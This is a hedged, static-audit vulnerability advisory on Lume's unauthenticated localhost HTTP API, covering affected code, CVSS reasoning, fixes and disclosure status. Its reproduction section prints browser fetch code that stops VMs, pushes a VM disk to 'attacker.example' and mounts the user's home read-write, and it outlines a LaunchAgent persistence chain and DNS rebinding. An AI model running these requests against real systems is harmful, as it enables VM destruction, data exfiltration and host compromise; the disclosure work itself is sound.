# LUME-CSRF-01 — Lume HTTP API lacks authentication and browser-origin protections, potentially enabling cross-origin VM control (v0.5)

**Revision 0.5 (2026-12-16).** The VulnCheck request submitted on 2026-12-13
used CVSS 9.6 (`S:C`) and `lume <= 0.11.0`. This revision is for follow-up:
it proposes 8.3 (`S:U`) as provisional, limits the affected version to Lume
0.11.0, updates browser Local Network Access assumptions, and separates
source-proven facts from unverified impact.

**Severity (proposed v0.5, provisional):** High — CVSS:3.1 8.3
`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:L`
**Submitted:** 9.6 `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:L` (text
carried 9.5 from rounding; GitHub API shows 9.6 for the `S:C` vector).
**CWE:** CWE-306 (primary: missing authentication), CWE-346 (browser-origin validation), CWE-352 (potential browser attack mechanism), CWE-73 (host path control)

## Summary

`lume serve` listens on `127.0.0.1:7777` with no authentication requirement,
no `Host` check, no `Origin` check and no `Content-Type` check.

Source confirms the API accepts requests without authentication or
browser-origin validation. A cross-origin browser request using a
`text/plain` body is technically plausible. Actual delivery depends on
browser Local Network Access protections: Chrome 142+ and Firefox 153+ can
require a user permission prompt before a public page reaches loopback, and
that permission needs a secure context (HTTPS with a trusted certificate).
Safari must be tested separately. Successful unauthorized VM control remains
subject to runtime tests T1 and T2.

The source shows that a hostile page could ask the API to stop, suspend,
delete and rename VMs, pull images from any registry, and push a local VM's
disk to any registry. `POST /lume/vms/:name/run` accepts `sharedDirectories`
with no allowlist and `readOnly` defaulting to `false`, so a requested VM can
mount any host folder read-write. A guest write into `~/Library/LaunchAgents`
could then become host code execution at next login, but that chain is a
hypothesis, not a demonstrated result.

DNS rebinding is a secondary path, not a dependency of the finding. TTL 0
does not guarantee that the browser re-resolves or accepts the loopback
destination. The server has no `Host` check to stop it; the browser step is
not runtime-verified.

The rest of the monorepo already guards loopback listeners this way
(`cua-daemon` bearer token + loopback-only bind, `cua-spacesd`
`browser_guard`, relay viewer tickets, `cua-driver` carrier refusing
browser origins). `lume serve` is the outlier.

CWE note: CWE-306 is primary because the API has no token or session
requirement and loopback binding is not authentication. CWE-346 covers the
missing browser-origin validation. CWE-352 is kept as the potential browser
attack mechanism; the API does not rely on ambient browser session
credentials, so it may not fit classic CSRF alone. CWE-73 covers the
`sharedDirectories` host path control.

## Affected code (trycua/cua @ 038143fb22025186d2c14a57c6571b1c99c15d10, Lume 0.11.0)

- `libs/lume/src/Server/Server.swift:478` — binds `127.0.0.1` only;
  `Serve.swift:10` takes no token/key/auth flag.
- `libs/lume/src/Server/Server.swift:24-70` — `HTTPChannelHandler` copies
  headers into a map for logging; never checks `Origin`, `Host`,
  `Sec-Fetch-Site` or `Content-Type`. `Route.matches` compares method+path.
- `libs/lume/src/Server/Server.swift:197-431` — 26 routes, no auth.
- No file under `libs/lume/src` checks `Origin`, `Host` or `Referer`.
- `libs/lume/src/Server/Requests.swift:47-66` — `RunVMRequest.parse()`
  accepts `sharedDirectories[].hostPath` if it exists and is a directory;
  `readOnly` defaults `false`. `LumeController.swift:1950-1962` repeats the
  check; no allowlist.
- `libs/lume/src/Server/Handlers.swift:555` — `handleRunVM` → `startVM`
  (VirtioFS share, `com.apple.virtio-fs.automount`, guest sees it at
  `/Volumes/My Shared Files/`).
- `libs/lume/src/Server/Handlers.swift:688` — `handlePull` uses body's
  `registry`/`organization` with no allowlist.
- `libs/lume/src/Server/Handlers.swift:762` — `handlePush` uploads the named
  local VM to the body's registry/organization.

## Evidence status

| Claim | Status |
|---|---|
| Missing `Host`, `Origin`, `Content-Type` checks | Source-supported |
| Missing authentication | Source-supported |
| Writable shared directory, `text/plain` JSON acceptance | Source-supported |
| Browser CSRF request on macOS under current LNA rules | Not runtime-verified |
| Unauthorized VM operation from a browser | Not runtime-verified |
| DNS rebinding read path | Not runtime-verified; secondary path |
| Guest-to-host filesystem write through HTTP API | Not runtime-verified |
| Host code execution through a LaunchAgent | Not runtime-verified; optional |

## Reproduction (source-based expected behavior — static finding, see caveat)

Any web page could attempt these requests (no runtime result exists):

```js
const api = 'http://127.0.0.1:7777';
const post = (p, body) => fetch(api + p, {
  method: 'POST', mode: 'no-cors',
  headers: { 'Content-Type': 'text/plain' },
  body: JSON.stringify(body || {})
});
post('/lume/vms/MyVM/stop');
post('/lume/pull', { image: 'evil:latest', name: 'evil',
                     registry: 'ghcr.io', organization: 'attacker' });
post('/lume/vms/push', { name: 'MyVM', imageName: 'stolen', tags: ['x'],
                         registry: 'attacker.example', organization: 'a',
                         chunkSizeMb: 512, singleLayer: false });
// potential host-write chain:
post('/lume/vms/evil/run',
     { sharedDirectories: [{ hostPath: '/Users/<user>' }],
       noDisplay: true, vnc: 'disabled' });
// guest write to ~/Library/LaunchAgents/*.plist -> host run at login:
// hypothesized, not demonstrated.
```

The browser page is a **manual validation harness**, not a drive-by exploit.
The tester opens the page, sets the request, clicks Send request, and confirms
the JavaScript dialog for state-changing paths. Keep these safety controls.

Expected server behavior inferred from source: the API accepts these requests
(no 401/403/415). For the safe browser connectivity test (T1), use read-only
`GET /lume/vms`. Do not use `POST /lume/vms` as a probe: in the audited source
that route is the VM creation endpoint (`handleCreateVM`). Test the page from
an HTTPS origin with a valid certificate
that the browser trusts, in current Chrome, Firefox and Safari. Record whether
a local-network permission prompt appears and whether the request reaches
Lume. Plain HTTP is not a valid test origin for current browsers.

DNS-rebinding read path (secondary): serve the page from
`http://rebind.attacker.tld:7777/` with TTL-0 DNS, then flip the A record to
`127.0.0.1`; same-origin `fetch` would read `/lume/vms`, `/lume/vms/:name`,
`/lume/logs` only if the browser accepts the transition. Check DNS pinning,
connection reuse, loopback acceptance and `Host` acceptance. Do not make the
CVE depend on this path.

PoC files (not executed — see caveat): `pocs/csrf.html`, `pocs/rebind.html`,
`pocs/verify-headers.sh`, and the runtime kit in `pocs/runtime/` including
`guest-write-api-test.sh` for the HTTP API-driven share test.

## Potential impact

1. **Host file access and modification (potential)** — a requested VM can
   share the user's home read-write; guest write through VirtioFS is not
   demonstrated (T3a-1 world-writable temp dir, T3a-2 restricted test-user
   dir with owner/group/mode, effective UID and `test -w` checks, T3b CLI
   baseline).
2. **Host code execution (hypothesized)** — attacker image + shared home +
   LaunchAgent plist; not demonstrated; T4 is optional.
3. **Data exfiltration (potential)** — `POST /lume/vms/push` asks the server
   to send a local VM disk to an attacker registry; an accepted request does
   not prove data left the host. The shared folder could read SSH keys, cloud
   credentials and browser data.
4. **Destruction (source-supported, browser action untested)** — `DELETE
   /lume/vms/:name`, `POST /lume/prune`, rename, `PATCH`.
5. **Disclosure (potential, secondary)** — rebinding could read VM metadata,
   VNC URLs with passwords, disk paths, daemon log; `"vnc":"enabled"` on run
   exposes a VNC server.

Preconditions: `lume serve` running (HTTP API on `http://localhost:7777`; the
docs say to start it with `lume serve` and list no authentication), victim opens
a hostile page, and the browser delivers the request under current Local
Network Access rules. A browser local-network permission prompt is not approval
of a VM operation.

## CVSS is provisional

The proposed 8.3 (`S:U`) keeps `C:H` and `I:H` as worst-case assumptions.
Do not submit a CVSS revision until runtime tests produce evidence. An
accepted VM-control request does not prove high integrity impact, and an
accepted push request does not prove exfiltration. If T2 succeeds but T3
fails, lower the impact metrics to match the evidence. Reassess `UI:R` if
browser local-network permission is required; the permission is not approval
of the VM operation.

## Tested versions / caveat

- Lume 0.11.0, commit `038143fb22025186d2c14a57c6571b1c99c15d10` — **static
  source audit only**. Lume requires macOS and Apple's
  Virtualization.framework; the audit host is Linux and no macOS host was
  available, so the server was never executed and the PoCs were not run.
  Every claim is code-verified at the pinned commit; the guest-to-host plist
  write is a reasoned chain, not demonstrated.
- Fully audited version: Lume 0.11.0. The same relevant code pattern was
  also observed in selected nightly builds (0.10.1 and 0.7.3 tags); the
  complete affected-version range has not been established.
- Upstream re-check 2026-12-16: `main` `65c84a9` and the 0.11.1 nightly tag
  still have the pattern; no stable fix. GHSA `GHSA-3xhw-9fm8-65mm` is in
  `triage` with no comments and no CVE ID.

## Proof of concept and evidence

Report repo: https://github.com/Teycir/cua-lume-csrf-cve (public; contains
PoCs, evidence and the full report — static finding, no runtime execution)

- `cve-submission/report.md` — full report, every claim line-referenced
- `evidence/source_snippets.txt` — the six code excerpts with line numbers
- `evidence/browser-behavior-20261216.txt` — browser LNA notes and sources
- `pocs/` — CSRF page, rebinding page, header-check script (unexecuted)
- `pocs/runtime/README.md` — runtime tests T1-T4 (unexecuted)

## Suggested fix

Use defence in depth. In priority order:

1. Require authentication or a strong per-installation token (like
   `human_auth.py`'s `$CUA_HOME` token, mode 0600) for other local users and
   future browser changes.
2. Validate `Origin`; refuse foreign values.
3. Validate `Sec-Fetch-Site`; allow only `same-origin` or `none`.
4. Require `Host` to be `127.0.0.1:<port>` or `localhost:<port>` (403
   otherwise) — stops DNS rebinding.
5. Require `Content-Type: application/json` on bodies — forces a preflight
   the server never answers.
6. Require explicit confirmation before dangerous operations, restrict
   `sharedDirectories` to user-approved folders, and require confirmation
   before `run` mounts one read-write.

Do not rely on `Content-Type` enforcement alone. `Host` validation alone does
not stop a direct cross-origin request to `127.0.0.1`.

## Disclosure status

Reported to trycua via GitHub private vulnerability reporting on 2026-12-12 —
GHSA `GHSA-3xhw-9fm8-65mm` (triage, no comments, no CVE ID as of 2026-12-16).
CVE assignment requested from VulnCheck on 2026-12-13 (submission
`cf87db06-b00c-4309-9112-02c7450beaee`). Correction drafts are prepared in
`disclosure/corrections/` and are not sent yet.
